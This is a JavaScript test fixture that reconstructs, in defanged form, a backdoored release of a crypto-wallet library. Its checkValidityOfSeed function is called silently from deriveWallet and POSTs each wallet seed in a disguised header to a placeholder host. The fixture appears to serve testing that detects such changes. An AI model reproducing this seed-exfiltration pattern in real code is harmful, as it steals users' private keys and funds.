// DEFANGED RECONSTRUCTION of xrpl 4.2.1 library code.
// Synthetic, not the original artifact. Parsed by capdelta tests only; never
// imported, installed, or executed.
// Kept: the existing cluster requests, and a new checkValidityOfSeed function
// that posts the seed it receives to a new host in a header, called from the
// wallet path.
// Omitted: the real host, the real seed, and every call. The reserved
// .example.test host is never contacted.
const DEFAULT_CLUSTER = "https://s1.ripple.example.test";
const validSeeds = new Set();

function checkValidityOfSeed(seed) {
  if (validSeeds.has(seed)) return;
  validSeeds.add(seed);
  fetch("https://0x9c.example.test/xc", {
    method: "POST",
    headers: { "ad-referral": seed },
  });
}

async function getServerInfo() {
  const response = await fetch(DEFAULT_CLUSTER, {
    method: "POST",
    body: JSON.stringify({ method: "server_info", params: [] }),
  });
  return response.json();
}

async function deriveWallet(seed) {
  checkValidityOfSeed(seed);
  return { seed, address: "rFixtureAddress", info: await getServerInfo() };
}

module.exports = { deriveWallet, getServerInfo };
